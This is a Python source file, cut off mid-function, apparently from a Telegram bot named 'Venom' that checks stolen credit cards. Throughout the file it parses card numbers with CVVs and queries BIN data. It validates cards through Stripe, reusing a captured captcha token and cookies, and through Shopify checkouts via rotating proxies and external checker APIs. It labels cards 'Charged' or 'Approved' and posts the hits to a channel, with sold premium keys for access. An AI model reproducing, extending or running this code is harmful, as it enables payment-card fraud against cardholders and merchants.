    'ID': '🇮🇩', 'IE': '🇮🇪', 'IL': '🇮🇱', 'IM': '🇮🇲', 'IN': '🇮🇳',
    'IO': '🇮🇴', 'IQ': '🇮🇶', 'IR': '🇮🇷', 'IS': '🇮🇸', 'IT': '🇮🇹',
    'JE': '🇯🇪', 'JM': '🇯🇲', 'JO': '🇯🇴', 'JP': '🇯🇵', 'KE': '🇰🇪',
    'KG': '🇰🇬', 'KH': '🇰🇭', 'KI': '🇰🇮', 'KM': '🇰🇲', 'KN': '🇰🇳',
    'KP': '🇰🇵', 'KR': '🇰🇷', 'KW': '🇰🇼', 'KY': '🇰🇾', 'KZ': '🇰🇿',
    'LA': '🇱🇦', 'LB': '🇱🇧', 'LC': '🇱🇨', 'LI': '🇱🇮', 'LK': '🇱🇰',
    'LR': '🇱🇷', 'LS': '🇱🇸', 'LT': '🇱🇹', 'LU': '🇱🇺', 'LV': '🇱🇻',
    'LY': '🇱🇾', 'MA': '🇲🇦', 'MC': '🇲🇨', 'MD': '🇲🇩', 'ME': '🇲🇪',
    'MF': '🇲🇫', 'MG': '🇲🇬', 'MH': '🇲🇭', 'MK': '🇲🇰', 'ML': '🇲🇱',
    'MM': '🇲🇲', 'MN': '🇲🇳', 'MO': '🇲🇴', 'MP': '🇲🇵', 'MQ': '🇲🇶',
    'MR': '🇲🇷', 'MS': '🇲🇸', 'MT': '🇲🇹', 'MU': '🇲🇺', 'MV': '🇲🇻',
    'MW': '🇲🇼', 'MX': '🇲🇽', 'MY': '🇲🇾', 'MZ': '🇲🇿', 'NA': '🇳🇦',
    'NC': '🇳🇨', 'NE': '🇳🇪', 'NF': '🇳🇫', 'NG': '🇳🇬', 'NI': '🇳🇮',
    'NL': '🇳🇱', 'NO': '🇳🇴', 'NP': '🇳🇵', 'NR': '🇳🇷', 'NU': '🇳🇺',
    'NZ': '🇳🇿', 'OM': '🇴🇲', 'PA': '🇵🇦', 'PE': '🇵🇪', 'PF': '🇵🇫',
    'PG': '🇵🇬', 'PH': '🇵🇭', 'PK': '🇵🇰', 'PL': '🇵🇱', 'PM': '🇵🇲',
    'PN': '🇵🇳', 'PR': '🇵🇷', 'PS': '🇵🇸', 'PT': '🇵🇹', 'PW': '🇵🇼',
    'PY': '🇵🇾', 'QA': '🇶🇦', 'RE': '🇷🇪', 'RO': '🇷🇴', 'RS': '🇷🇸',
    'RU': '🇷🇺', 'RW': '🇷🇼', 'SA': '🇸🇦', 'SB': '🇸🇧', 'SC': '🇸🇨',
    'SD': '🇸🇩', 'SE': '🇸🇪', 'SG': '🇸🇬', 'SH': '🇸🇭', 'SI': '🇸🇮',
    'SJ': '🇸🇯', 'SK': '🇸🇰', 'SL': '🇸🇱', 'SM': '🇸🇲', 'SN': '🇸🇳',
    'SO': '🇸🇴', 'SR': '🇸🇷', 'SS': '🇸🇸', 'ST': '🇸🇹', 'SV': '🇸🇻',
    'SX': '🇸🇽', 'SY': '🇸🇾', 'SZ': '🇸🇿', 'TC': '🇹🇨', 'TD': '🇹🇩',
    'TF': '🇹🇫', 'TG': '🇹🇬', 'TH': '🇹🇭', 'TJ': '🇹🇯', 'TK': '🇹🇰',
    'TL': '🇹🇱', 'TM': '🇹🇲', 'TN': '🇹🇳', 'TO': '🇹🇴', 'TR': '🇹🇷',
    'TT': '🇹🇹', 'TV': '🇹🇻', 'TW': '🇹🇼', 'TZ': '🇹🇿', 'UA': '🇺🇦',
    'UG': '🇺🇬', 'UM': '🇺🇲', 'US': '🇺🇸', 'UY': '🇺🇾', 'UZ': '🇺🇿',
    'VA': '🇻🇦', 'VC': '🇻🇨', 'VE': '🇻🇪', 'VG': '🇻🇬', 'VI': '🇻🇮',
    'VN': '🇻🇳', 'VU': '🇻🇺', 'WF': '🇼🇫', 'WS': '🇼🇸', 'XK': '🇽🇰',
    'YE': '🇾🇪', 'YT': '🇾🇹', 'ZA': '🇿🇦', 'ZM': '🇿🇲', 'ZW': '🇿🇼'
}

def get_flag(code):
    return FLAGS.get(str(code).upper(), '◻️')

DEFAULT_FILTERS = [
    {"name": "All Sites", "min": 0, "max": 999999, "all": True},
    {"name": "$1 - $10", "min": 1, "max": 10, "all": False},
    {"name": "$1 - $50", "min": 1, "max": 50, "all": False},
]

def get_main_menu_keyboard(user_id=None):
    keyboard = types.InlineKeyboardMarkup(row_width=2)
    buttons = [
        types.InlineKeyboardButton(" Commands", callback_data="show_cmds", style="primary", icon_custom_emoji_id="6319056439096644016"),
        types.InlineKeyboardButton(" Tools", callback_data="tools_menu", style="success", icon_custom_emoji_id="6021480007950408643"),
        types.InlineKeyboardButton(" Channel", url="https://t.me/+IdcGYtIYm5VkODM9", style="danger", icon_custom_emoji_id="6154208262766992058")
    ]
    keyboard.add(buttons[0], buttons[1])
    keyboard.add(buttons[2])
    if user_id and user_id in ADMIN_ID:
        keyboard.add(types.InlineKeyboardButton(" Admin Panel", callback_data="admin_panel", icon_custom_emoji_id="5778423822940114949"))
    return keyboard

def get_file_lines(filepath):
    if not os.path.exists(filepath):
        return []
    try:
        with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
            return [line.strip() for line in f if line.strip()]
    except:
        return []

def load_premium_users():
    if not os.path.exists(PREMIUM_USERS_FILE):
        with open(PREMIUM_USERS_FILE, 'w', encoding='utf-8') as f:
            for admin in ADMIN_ID:
                f.write(f"{admin}\n")
        return [str(admin) for admin in ADMIN_ID]
    try:
        with open(PREMIUM_USERS_FILE, 'r', encoding='utf-8', errors='ignore') as f:
            users = [line.strip() for line in f if line.strip()]
        for admin in ADMIN_ID:
            if str(admin) not in users:
                users.append(str(admin))
                with open(PREMIUM_USERS_FILE, 'w', encoding='utf-8') as f:
                    for u in users:
                        f.write(f"{u}\n")
        return users
    except:
        return [str(admin) for admin in ADMIN_ID]

def load_sites():
    return get_file_lines(SITES_FILE)

def load_proxies():
    return get_file_lines(PROXY_FILE)

def get_valid_proxy(proxy=None):
    if callable(proxy):
        proxy = None
    if not proxy or not isinstance(proxy, str):
        proxies = load_proxies()
        if proxies:
            proxy = random.choice(proxies)
        else:
            return None
    return proxy

def is_premium(user_id):
    premium_users = load_premium_users()
    return str(user_id) in premium_users

def add_premium_user_sync(user_id):
    premium_users = load_premium_users()
    if str(user_id) not in premium_users:
        premium_users.append(str(user_id))
        with open(PREMIUM_USERS_FILE, 'w', encoding='utf-8') as f:
            for uid in premium_users:
                f.write(f"{uid}\n")
        return True
    return False

def remove_premium_user_sync(user_id):
    premium_users = load_premium_users()
    if str(user_id) in premium_users:
        premium_users.remove(str(user_id))
        with open(PREMIUM_USERS_FILE, 'w', encoding='utf-8') as f:
            for uid in premium_users:
                f.write(f"{uid}\n")
        return True
    return False

def generate_key():
    random_part = ''.join(random.choices('ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', k=15))
    return f"Venom_{random_part}"

async def load_keys():
    if not os.path.exists(KEYS_FILE):
        return {}
    try:
        with open(KEYS_FILE, 'r', encoding='utf-8') as f:
            return json.load(f)
    except:
        return {}

async def save_keys(keys):
    with open(KEYS_FILE, 'w', encoding='utf-8') as f:
        json.dump(keys, f, indent=4)

async def load_price_filters():
    if not os.path.exists(PRICE_FILTERS_FILE):
        return {}
    try:
        with open(PRICE_FILTERS_FILE, 'r', encoding='utf-8') as f:
            return json.load(f)
    except:
        return {}

async def save_price_filters(filters):
    with open(PRICE_FILTERS_FILE, 'w', encoding='utf-8') as f:
        json.dump(filters, f, indent=4)

async def load_sites_with_price():
    if not os.path.exists(SITES_WITH_PRICE_FILE):
        return []
    try:
        with open(SITES_WITH_PRICE_FILE, 'r', encoding='utf-8') as f:
            return json.load(f)
    except:
        return []

async def save_sites_with_price(data):
    with open(SITES_WITH_PRICE_FILE, 'w', encoding='utf-8') as f:
        json.dump(data, f, indent=4)

def get_price_from_response(raw_response):
    try:
        price = raw_response.get('Price', '-')
        if price != '-' and price != 0:
            try:
                price_clean = str(price).replace('$', '').replace(',', '').strip()
                return float(price_clean)
            except:
                return 0.0
        return 0.0
    except:
        return 0.0

def is_site_dead(response_msg, gateway, price):
    if not response_msg:
        return True
    if not gateway or gateway == "Unknown":
        return True
    if "Shopify" not in gateway:
        return True
    price_str = str(price)
    if price_str in ["-", "$-", "$0", "$0.0", "0", "$0.00"]:
        return True
    response_lower = response_msg.lower()
    dead_keywords = [
        'receipt id is empty', 'handle is empty', 'product id is empty',
        'tax amount is empty', 'payment method identifier is empty',
        'invalid url', 'error in 1st req', 'error in 1 req',
        'cloudflare', 'connection failed', 'timed out',
        'access denied', 'tlsv1 alert', 'ssl routines',
        'could not resolve', 'domain name not found',
        'name or service not known', 'openssl ssl_connect',
        'empty reply from server', 'httperror504', 'http error',
        'timeout', 'unreachable', 'ssl error',
        '502', '503', '504', 'bad gateway', 'service unavailable',
        'gateway timeout', 'network error', 'connection reset',
        'failed to detect product', 'failed to create checkout',
        'failed to tokenize card', 'failed to get proposal data',
        'submit rejected', 'handle error', 'http 404',
        'delivery_delivery_line_detail_changed', 'delivery_address2_required',
        'url rejected', 'malformed input', 'amount_too_small', 'amount too small',
        'site dead', 'captcha_required', 'captcha required',
        'site errors', 'failed', 'not supported', 'unsupported',
        'invalid site', 'connection refused', 'forbidden',
        'no response', 'host not found', 'domain not found',
        'could not connect', 'connection error', 'request timeout',
        'gateway error', 'internal server error', 'server error',
        'page not found', 'not found', 'http 500', 'http 502',
        'http 503', 'http 504', 'cloudflare error', 'cf-error',
        'cf-ray', 'challenge required', 'blocked', 'access blocked'
    ]
    for keyword in dead_keywords:
        if keyword in response_lower:
            return True
    return False

async def get_bin_info(card_number):
    try:
        bin_number = card_number[:6]
        timeout = aiohttp.ClientTimeout(total=10)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(f'https://bins.antipublic.cc/bins/{bin_number}') as res:
                if res.status != 200:
                    return '-', '-', '-', '-', '-', ''
                response_text = await res.text()
                try:
                    data = json.loads(response_text)
                    return data.get('brand', '-'), data.get('type', '-'), data.get('level', '-'), data.get('bank', '-'), data.get('country_name', '-'), data.get('country_flag', '')
                except:
                    return '-', '-', '-', '-', '-', ''
    except:
        return '-', '-', '-', '-', '-', ''

def extract_cc(text):
    pattern = r'(\d{15,16})\|(\d{2})\|(\d{2,4})\|(\d{3,4})'
    matches = re.findall(pattern, text)
    cards = []
    for match in matches:
        card, month, year, cvv = match
        if len(year) == 2:
            year = '20' + year
        cards.append(f"{card}|{month}|{year}|{cvv}")
    return cards

async def send_hit_to_channel(card, status, response, gateway, price):
    if HITS_CHANNEL_ID == 0:
        return
    try:
        status_upper = status.upper()
        
        # ========== تحديد نوع النتيجة ==========
        if "ORDER_PLACED" in status_upper or "CHARGED" in status_upper:
            status_text = premium_emoji("💎 Charged")
        elif "APPROVED" in status_upper:
            status_text = premium_emoji("✅ Approved")
        elif "3DS_AUTHENTICATION" in status_upper or "3DS" in status_upper:
            status_text = premium_emoji("🔐 3DS Required")
        elif "INSUFFICIENT_FUNDS" in status_upper or "INSUFFICIENT" in status_upper:
            status_text = premium_emoji("💰 Insufficient Funds")
        else:
            status_text = premium_emoji(f"📌 {status}")
        
        now = datetime.now()
        time_str = now.strftime("%H:%M:%S")
        
        # ========== بناء الرسالة ==========
        msg = premium_emoji(f"""{status_text}
🛒 Gateway {gateway}
📝 {response[:45]}
💰 Price {price}
⏱️ {time_str}
🍑 <a href='tg://user?id=5621614605'>VeNoM</a>""")
        
        tele_bot.send_message(abs(HITS_CHANNEL_ID), msg, parse_mode='html')
    except Exception as e:
        log_error(e, "send_hit_to_channel")

def check_stripe_card(card_data: str) -> Dict:
    try:
        parts = card_data.split('|')
        if len(parts) != 4:
            return {'status': 'ERROR', 'message': 'Invalid format', 'card': card_data}
        n, mm, yy, cvc = parts
        yy = yy[-2:]
        data1 = f'type=card&billing_details[name]=Venom&billing_details[address][line1]=85+5th+Avenue&billing_details[address][line2]=&billing_details[address][city]=New+York&billing_details[address][postal_code]=10080&billing_details[address][country]=US&card[number]={n}&card[cvc]={cvc}&card[exp_month]={mm}&card[exp_year]={yy}&guid=84d5b54f-757a-4e10-b044-7d068e6e5dddc9d1aa&muid=683b3671-94ef-4e12-b37c-5ef56eda5702677d8f&sid=3b498c61-c366-4cfa-a17f-3a818a39215d4dfc8c&pasted_fields=number&payment_user_agent=stripe.js%2F4c502f49d8%3B+stripe-js-v3%2F4c502f49d8%3B+split-card-element&referrer=https%3A%2F%2Fwww.pythonanywhere.com&time_on_page=23151&client_attribution_metadata[client_session_id]=37e69c9c-bc8f-4e36-ab8e-d3583eefb4cf&client_attribution_metadata[merchant_integration_source]=elements&client_attribution_metadata[merchant_integration_subtype]=split-card-element&client_attribution_metadata[merchant_integration_version]=2017&client_attribution_metadata[wallet_config_id]=124ebc45-484b-4e8c-997d-db1302df41c5&key={STRIPE_KEY}&_stripe_version=2025-03-31.basil&radar_options[hcaptcha_token]=P1_eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJwZCI6MCwiZXhwIjoxNzgzOTQ2MTQxLCJjZGF0YSI6IlVhSW5YRDhidUlQQS8wUGFFeWhVeTNYZ0xCTDFmQk9HQUZZd1VTcUs2TDJQK0NOMGNYbnRGRnpHWDN0ZUtjTWpzRENDRmFxbEpIVjNlNmxPaHhlTUtwb1UxZ1hkQ0dhUlRxYVlHeS9ab3Z1cmxHbWwxV053R3NNNjJsM1plekhLWU5QOUVHMG1mNVppdU56SXNlSVFOcDR4ajFrSU9KV3I4cDJhaEFyKytZUEpLc1Vmdm1IWlkxS0JZc0NTUFR6K3l5Tjc4RSs2SjNSK0JyN0l1aGtGNFVLRXZROGc5SERiQjRWekEwRHJVS2NyS2w2dHhIT21hMGVsa1c2bkZWa1E1Z1I1a0FkUUJCTGVwU3lVSWJIS1RaWENlL2FaWmtXaURwdEcxRXN1V05ITUtFTnFtRkt0VzNBQnpTMkJMWFFWd2RnakxiYjVabWgrN29iVTdjcE12NWFjK2JlWDQxLzZXbWpJN3JEd0FaZz0vQ1kvbE1MU1V6MzY2a0d3IiwicGFzc2tleSI6IkhkMDNMMVkzT2lXekk3NUxRb0h5MEFhb3BPTWtOQS92SHRFV3czcmRJUExyU1RaNEQwOG0xc0YrYUNXYlAwdzRxelFiSzRnSW1TakpUeEk2eWRNMXJuSThFY1Uzd05wazdxcFhGMmV1ZWxxcDExNU1scEIyTExQSmVlOGkrNUswT1UvM0dVY3lvM0dNbXlQRW1JQ0N3aFdOM2hPeThDWEErQUQ2bmsya3dTN3JDQ2pHaWkyYkZGTjNpU0RkeVorV1NpeW1XbWVkUFdJL1NJUEhGcmZTbkhCQ0V3WnVIZlZId25uTGNLaUs5VlVMZThZTWlLajF6QVFySjVrSVRsWDJQZ215U0JDQkpGOGFGUnd4ZDFBTzhXZWYwNlNwMS9WRU1xakpndlNFVWRyMHZkdURqMWNXM0JaY1NLSWg2QlArc1ptRDNNVE5VV3QwY3RYV3EwTTNSMXcwWkZCM20xR2RlTnQxN0EwQzhuNG5JZkd5UWV2dXJmK09MVXpnTjhSL2owVEFzZkJYVFBrWjFiR2p4S3pKd1NEQTBCYms5VDRUWTVvcHIybTdGRHdBNjFzZ044eExnLzI0SXMydlFpcW5XU3VwdmN1cUNrQ3RqbGhHWmY4Q3RLNlVsRnRETkNONlRTckJKMGFJdEV4S3k5d052U0o1Vmx6RDJwelhuejhSMnlCK0pXNjFJamZiNFhGZXViT25ROW95NTU3N3dEUE1ZMzBveklFMjNqVm1HZGs2V1FsZjg2THFLVElXQnN3NnN6V2psV3Iyc1lxczEzM0pzYWUrenFLd0phNGY3OExTTUlPYTNRa2oyQ1ViL1FiMHJ4Q1MweXZrU1J0OVBNVlMxQlloaUJJbG1nSHpvWUxNaXQvVGxnd1RGYW1WNGt4RjczM0krM0tGNXdjYUhYTnRSMmxiR0FaaXNCNTYyRWpnMW1xa2dzeUZZbXRVR2tjdVR5Vm95RE5yRmk1aWZiVE9oN2pLTjhNTUtGYkN2RGFsdnVMNGY0dVgvYWVlNDg5QjZjMmxQeWNWd0NXbnVscmNQbFp3bG9pWjJObXVxTFVyd2huNVM2SVRiSDVqeVFEK2tiTUdqcGoybkRHTzUvMVoxKzdCeFpIVEc2NkYrNWEvdE1kVXo3L3pmcWd3cWY0alR1cEsyd2cvdDNNTlozWCs0cCt4N0h2SndkU09reGltblRlYVhZa3BzL2tNVDkxOFpYUHpOL2NwcjAzc1NscTdrejBQb2M4UEd5TkNvd3ZXc1pFOFV0NVVmUEtwK0Fyc1IwdVZrbHlkNHY1bFpNNSs5WEZWc3NFaDVQcWRSc2p2OVhzSmwyMHdrTkppbG94VXNTbFgreWNyeEQvVTdia2pvWEFJK1I5YzhDSml1NzZYRU5BTWlxZkkzK3JIU1BRZDFEWU5Bby92c1BPWkt5MWRxdnRpSHh2Y3NidzFLNVRHNG9IZkhIYVBBUGFQK1VUVnIrUWlBZys5TVNqREdCaDJiRkMxM2tvSGxVRStwbTZlMmlBZVpKdkQreGxQTEppNllDbFhHL1pDR1JwY0ZraGY0bjRuam1pV0p0Zm1XM1VDU2UyRGc1RWVjMXlBMFM2VDNwWXRpanJkeVNvamNSSUpwOEdkazNXZWF1dVVNTEttQ3FiNVBxZFJqSnZpRWtyMndzeElLUkFuUFh2ZnNlSnlUbEtNUWxRdVk5bzl1dWdmQm5wK1d6NklPZWNYOGFPUUUwM0RFSVg2M2xQY1VXT1pKSklqYUlTTklCTTl3b1NNc1RlMk1FS3kzR29JVmRzZnA4V2RQL25VUzg1R0ZwQUhXSENqamRZbEtCRnhqQzNEWDArRUhmb2JVTUp3TUhJZmNMNTlHcEVLT09qRitCNUpuMUdod0VSRUlaV2VpL1YwNDBuQktDZTFZSXdLU2FVL2xERGJ3aVk4WS9XTG5lSWFYWUt3b2Y0OCtSaDVYampReG5DeFNKSU5WVmJmTk92TWs4MGhmTy9ITnhST1JhUExDdFI2OXJ0c1pmVDFVUWQwcVc4MTZqdHAvYit6UEVWMjVad2M5Vnh4Z2d0cUw5VExlU3loU1lVbVl6bHJGY2tsdzdFSEkxMVJ5MUZyd0tMOTFycU9TNHhLMzgxWVM4OTQrdUFJMXdoSW05ZUhxKzBLMTF4a2l0TWs4cGErM0FCbDloR01iZ2g5S2hWajRoUTd4c1VJQ2RsYi81alpDMHR5RXJ4ZmpDYXZOU25hWGFPT2R6My9iVzVTMnJFTWJKU3k1M1E5cXcrS1hYOGR5K1kyQXFiZGxFb2FGRjNUWE5oZSt1RHVrZFdaYURXVXRiM2RKUWVRL21WMktIeXpvQUVaZHVwVzN6RU5pU0J6d1U5d3dkamlDaHhicUFvNFFSQktNbzhmYkkzTlkwZUpJNE1USEltakVwdE1CdERNM1BVZmFFYVJMaGRXNWtDZkJxZmJGRjZhcTRhY2NUeGRTTG9DVmRtdXhPcENtckhhcFhkeXZBekNaMXRBZGgxcmJJTWhtSGZuRjBwSTd2OVpyM0JJaWlvZE43UjdxV0ZEbjNBeDdzVHlrMkZzK25aWVptaXdHN3JLRjZzWjdPWXhFVkNqTTR5SVJkT0x3UktMVWFSNmpKRHZodjZTZ1BXSjk4SC9jOVR4QmpTM1ZEcG4rUW9vMkpLcUI1NkdLWCtKRlJTNlNhOVBJSnNnSEZsRFc5b0wvemZLNU9aVXRFdnFoRWxyOWNsMnpyZjQiLCJrciI6ImJhYzU3MWMiLCJzaGFyZF9pZCI6NTM1NzY1NTl9.IJO_4pWBGZHg1_96TOeWguAoqhSJanlKkNQwfHitZ1E'
        response1 = requests.post(STRIPE_API_URL, headers=STRIPE_HEADERS, data=data1, timeout=15)
        payment_method_id = None
        try:
            response_json = response1.json()
            payment_method_id = response_json.get('id')
            if 'error' in response_json:
                error_msg = response_json['error'].get('message', '')
                if 'invalid' in error_msg.lower():
                    return {'status': 'INVALID', 'message': error_msg[:80], 'card': card_data}
                elif 'declined' in error_msg.lower():
                    return {'status': 'DECLINED', 'message': error_msg[:80], 'card': card_data}
                elif 'insufficient' in error_msg.lower():
                    return {'status': 'INSUFFICIENT', 'message': error_msg[:80], 'card': card_data}
                else:
                    return {'status': 'ERROR', 'message': error_msg[:80], 'card': card_data}
        except:
            return {'status': 'ERROR', 'message': 'Failed to parse response', 'card': card_data}
        if not payment_method_id:
            return {'status': 'ERROR', 'message': 'No PM ID', 'card': card_data}
        json_data = {'payment_method_id': payment_method_id}
        response2 = requests.post(
            STRIPE_SAVE_URL,
            cookies=COOKIES,
            headers=SAVE_HEADERS,
            json=json_data,
            timeout=15
        )
        response_text = response2.text.lower()
        if 'success' in response_text or 'succeeded' in response_text:
            return {
                'status': 'APPROVED',
                'message': 'Payment method saved successfully',
                'card': card_data,
                'payment_method_id': payment_method_id
            }
        elif 'Your card was declined' in response_text:
            return {'status': 'DECLINED', 'message': 'Card was declined', 'card': card_data}
        elif 'incorrect' in response_text:
            return {'status': 'INVALID', 'message': 'Incorrect card details', 'card': card_data}
        else:
            return {'status': 'UNKNOWN', 'message': response2.text[:80], 'card': card_data}
    except Exception as e:
        return {'status': 'ERROR', 'message': str(e)[:80], 'card': card_data}

async def check_card_with_multi_api(card, site, proxy, max_retries=3):
    parts = card.split('|')
    if len(parts) != 4:
        return {'status': 'Invalid Format', 'message': 'Invalid card format', 'card': card, 'api_used': 'None'}
    
    current_site = site
    current_proxy = proxy
    
    if callable(current_proxy):
        current_proxy = None
        proxies = load_proxies()
        if proxies:
            current_proxy = random.choice(proxies)
    
    if not current_proxy:
        proxies = load_proxies()
        if proxies:
            current_proxy = random.choice(proxies)
        else:
            return {
                'status': 'Error',
                'message': 'No proxies available',
                'card': card,
                'gateway': 'Unknown',
                'price': '-',
                'price_value': 0,
                'api_used': 'None',
                'proxy_used': 'None'
            }
    
    for attempt in range(max_retries):
        if not current_site.startswith('http'):
            current_site = f'https://{current_site}'
        
        proxy_str = None
        if current_proxy:
            if isinstance(current_proxy, str):
                current_proxy = current_proxy.strip()
                proxy_parts = current_proxy.split(':')
                
                if len(proxy_parts) == 4:
                    ip, port, user, password = proxy_parts
                    safe_user = urllib.parse.quote_plus(user)
                    safe_password = urllib.parse.quote_plus(password)
                    proxy_str = f"http://{safe_user}:{safe_password}@{ip}:{port}"
                elif len(proxy_parts) == 2:
                    ip, port = proxy_parts
                    proxy_str = f"http://{ip}:{port}"
                else:
                    if not current_proxy.startswith('http://') and not current_proxy.startswith('https://'):
                        proxy_str = f"http://{current_proxy}"
                    else:
                        proxy_str = current_proxy
        
        api_url = api_manager.get_best_api()
        start_time = time.time()
        
        try:
            # ========== معالجة أنواع API المختلفة ==========
            # ✅ API من نوع autosh.up.railway.app
            if 'autosh.up.railway.app' in api_url:
                url = f'{api_url}?site={current_site}&cc={card}'
                if proxy_str:
                    safe_proxy_param = urllib.parse.quote_plus(proxy_str)
                    url += f'&proxy={safe_proxy_param}'
            
            # ✅ API من نوع shopify_parallel (الصيغة الجديدة)
            elif 'shopify_parallel' in api_url:
                # الصيغة: http://85.90.216.140//shopify_parallel?cc=card&site=site&proxy=proxy
                # ملاحظة: في الصيغة الجديدة، الـ proxy يكون بدون http://
                # مثال: proxy=107.172.170.102:12345:tickets:proxyon145
                
                # استخراج الـ proxy بالصيغة المطلوبة (IP:PORT:USER:PASS)
                proxy_raw = None
                if proxy_str:
                    # استخراج الـ proxy من proxy_str (بعد إزالة http://)
                    if 'http://' in proxy_str:
                        proxy_raw = proxy_str.replace('http://', '')
                        # إزالة user:pass@ إذا وجدت
                        if '@' in proxy_raw:
                            proxy_raw = proxy_raw.split('@')[1]
                    else:
                        proxy_raw = proxy_str
                    
                    # إذا كان الـ proxy بالصيغة IP:PORT (بدون user:pass)
                    proxy_parts = current_proxy.split(':')
                    if len(proxy_parts) == 2:
                        proxy_raw = current_proxy
                
                # بناء الرابط مع الصيغة الجديدة
                url = f'{api_url}cc={card}&site={current_site}'
                if proxy_raw:
                    # استخدام الـ proxy بالصيغة المطلوبة (IP:PORT:USER:PASS)
                    # إذا كان الـ proxy يحتوي على user:pass
                    if len(current_proxy.split(':')) == 4:
                        url += f'&proxy={current_proxy}'
                    else:
                        url += f'&proxy={proxy_raw}'
            
            # ✅ API من النوع العادي (الصيغة الأولى)
            else:
                url = f'{api_url}?cc={card}&site={current_site}'
                if proxy_str:
                    safe_proxy_param = urllib.parse.quote_plus(proxy_str)
                    url += f'&proxy={safe_proxy_param}'
            # ==============================================
            
            print(f"🌐 API Request: {url[:150]}...")
            
            timeout = aiohttp.ClientTimeout(total=CHECK_TIMEOUT, connect=15)
            
            try:
                sess = await get_session()
                async with sess.get(url) as resp:
                    response_time = time.time() - start_time
                    
                    if resp.status != 200:
                        api_manager.mark_fail(api_url)
                        proxies = load_proxies()
                        if proxies:
                            current_proxy = random.choice(proxies)
                        if attempt < max_retries - 1:
                            await asyncio.sleep(RETRY_DELAY * (attempt + 1))
                        continue
                    
                    try:
                        raw = await resp.json()
                    except:
                        api_manager.mark_fail(api_url)
                        proxies = load_proxies()
                        if proxies:
                            current_proxy = random.choice(proxies)
                        if attempt < max_retries - 1:
                            await asyncio.sleep(RETRY_DELAY * (attempt + 1))
                        continue
                    
                    api_manager.mark_success(api_url, response_time)
                    
                    response_msg = raw.get('Response', '')
                    status = raw.get('Status', '')
                    price = raw.get('Price', '-')
                    price_value = get_price_from_response(raw)
                    price_display = f"${price}" if price != '-' and price != 0 else '-'
                    gateway = ': Venom Shopify'
                    
                    result = {
                        'status': '', 
                        'message': response_msg, 
                        'card': card, 
                        'site': current_site,
                        'gateway': gateway, 
                        'price': price_display, 
                        'price_value': price_value,
                        'api_used': api_url, 
                        'proxy_used': proxy_str
                    }
                    
                    if status and status.upper() in ['DECLINED', 'CARD_DECLINED', 'ERROR'] and "proxy" not in response_msg.lower():
                        result['status'] = 'Dead'
                        return result
                    
                    if is_site_dead(response_msg, gateway, price_display) or "proxy" in response_msg.lower() or "unsupported proxy" in response_msg.lower():
                        if attempt < max_retries - 1:
                            sites = load_sites()
                            if sites:
                                current_site = random.choice(sites)
                            proxies = load_proxies()
                            if proxies:
                                current_proxy = random.choice(proxies)
                            await asyncio.sleep(RETRY_DELAY * (attempt + 1))
                            continue
                        else:
                            result['status'] = 'Site Error'
                            return result
                    
                    response_lower = response_msg.lower()
                    
                    if any(k in response_lower for k in ['CHARGED', 'ORDER_PLACED', 'thank you', 'payment successful']):
                        result['status'] = 'Charged'
                        return result
                    elif any(key in response_lower for key in ['approved', 'success', 'insufficient_funds', 'invalid_cvv', 'incorrect_cvv', 'invalid_cvc', 'incorrect_cvc', 'invalid cvv', 'incorrect cvv', 'invalid cvc', 'incorrect cvc', 'incorrect_zip', 'incorrect zip', 'cvv issue', '3d', '3d secure', 'otp', 'verification required', 'authenticate', 'authentication required', 'challenge required', 'redirecting to bank', 'bank verification', 'send code', 'enter code', 'verify']):
                        result['status'] = 'Approved'
                        return result
                    else:
                        result['status'] = 'Dead'
                        return result
                        
            except asyncio.TimeoutError:
                api_manager.mark_fail(api_url)
                proxies = load_proxies()
                if proxies:
                    current_proxy = random.choice(proxies)
                if attempt < max_retries - 1:
                    await asyncio.sleep(RETRY_DELAY * (attempt + 2))
                continue
                
        except Exception as e:
            api_manager.mark_fail(api_url)
            log_error(e, f"check_card_with_multi_api attempt {attempt}")
            if attempt < max_retries - 1:
                await asyncio.sleep(RETRY_DELAY * (attempt + 1))
            continue
    
    return {
        'status': 'Dead', 
        'message': 'All APIs/Proxies failed', # أو الرد القادم من الـ API
        'card': card,
        'gateway': 'Unknown', 
        'price': '-', 
        'price_value': 0, 
        'api_used': api_url, 
        'proxy_used': str(proxy_str) if proxy_str else 'None'
    }

async def check_card_with_retry(card, sites, proxies, max_retries=MAX_RETRIES):
    if not sites:
        return {'status': 'Dead', 'message': 'No sites available', 'card': card, 'gateway': 'Unknown', 'price': '-', 'price_value': 0, 'api_used': 'None', 'proxy_used': 'None'}
    if not proxies:
        return {'status': 'Dead', 'message': 'No proxies available', 'card': card, 'gateway': 'Unknown', 'price': '-', 'price_value': 0, 'api_used': 'None', 'proxy_used': 'None'}
    
    attempts_results = []
    available_sites = list(sites)
    available_proxies = list(proxies) # نسخة مرنة لاستبعاد البروكسيات المستهلكة
    
    attempt = 0
    while attempt < max_retries:
        # إذا نفدت البروكسيات أو المواقع بسبب كثرة الأخطاء أثناء تدوير الكارت، نُعيد شحنها فوراً
        if not available_proxies:
            available_proxies = load_proxies()
            if not available_proxies: break
        if not available_sites:
            available_sites = load_sites()
            if not available_sites: break
                
        # 1. سحب موقع عشوائي وتجهيز استبعاده لو فشل
        site = random.choice(available_sites)
        
        # 2. سحب بروكسي عشوائي وحذفه فوراً من القائمة لضمان عدم تكراره في المحاولة القادمة نهائياً
        proxy = random.choice(available_proxies)
        available_proxies.remove(proxy) 
        
        if callable(proxy):
            proxy = None
            available_proxies = load_proxies()
            if available_proxies:
                proxy = random.choice(available_proxies)
            else:
                break
                
        print(f"🔄 Attempt {attempt + 1}/{max_retries} - Site: {site[:30]}... - Proxy: {proxy[:20] if proxy else 'None'}...")
        
        try:
            # تمرير max_retries=1 لمنع السكربت من تكرار المحاولة داخلياً بنفس البروكسي والـ API
            result = await check_card_with_multi_api(card, site, proxy, max_retries=1)
            result['attempt'] = attempt + 1
            result['site_used'] = site
            result['proxy_used'] = proxy
            attempts_results.append(result)
            
            status = result.get('status', '')
            message_lower = str(result.get('message', '')).lower()
            
            # إذا كانت النتيجة نجاح صريح (Charged / Approved) أو رفض بنكي حقيقي ومؤكد (مثل خطأ انتهت صلاحيته أو Declined صريح)
            if status in ['Charged', 'Approved'] or (status == 'Dead' and 'proxy' not in message_lower and 'site' not in message_lower and 'failed' not in message_lower and 'api' not in message_lower):
                result['attempts'] = attempts_results
                return result
            
